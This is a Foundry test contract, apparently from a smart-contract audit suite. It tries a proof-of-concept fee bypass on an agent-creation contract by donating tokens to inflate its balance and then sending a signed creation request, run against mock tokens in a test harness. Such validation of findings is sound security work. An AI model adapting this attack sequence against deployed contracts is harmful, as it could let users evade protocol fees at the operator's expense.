// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "forge-std/Test.sol";

contract Exploit_9119_L02_r3 is ExhibitHarness {
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    uint256 constant PK = 0xA11CE;

    function exploit() internal override {
        address attacker = vm.addr(PK);
        address victim = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        // Owner configures payment token and create-agent cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Fund attacker and approve protocol
        mockToken.mint(attacker, 10_000e18);
        vm.startPrank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Donate to inflate contract balance (claimed inflation vector)
        mockToken.transfer(address(blueprint), 5_000e18);

        // Top up with 1 token
        blueprint.userTopUp(address(mockToken), 1);

        // Build signed agent creation request
        bytes32 pid = keccak256("attack-project-l02");
        string memory proposal = "base64proposal";
        string memory url = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 feeBefore = mockToken.balanceOf(FEE_WALLET);
        blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), url, address(mockToken), sig);
        uint256 feeAfter = mockToken.balanceOf(FEE_WALLET);
        vm.stopPrank();

        // Harmful outcome: attacker should have bypassed the 100e18 fee
        assertEq(feeAfter - feeBefore, 0, "fee was paid, no bypass");
    }
}
